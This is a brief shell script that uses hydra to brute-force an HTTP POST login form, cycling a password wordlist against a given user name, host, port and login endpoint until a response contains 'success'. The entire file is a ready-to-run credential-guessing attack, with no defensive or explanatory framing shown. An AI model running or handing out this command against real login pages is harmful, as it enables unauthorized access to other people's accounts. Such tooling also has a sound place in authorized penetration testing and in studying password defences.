#!/bin/sh

echo "---- [BRUTE FORCE LOGIN] ----"
hydra -l "$USERNAME" -P "$WORDLIST" \
    -s "$TARGET_PORT" \
    "$TARGET_HOST" \
    http-post-form \
    "$LOGIN_ENDPOINT:username=^USER^&password=^PASS^:S=success"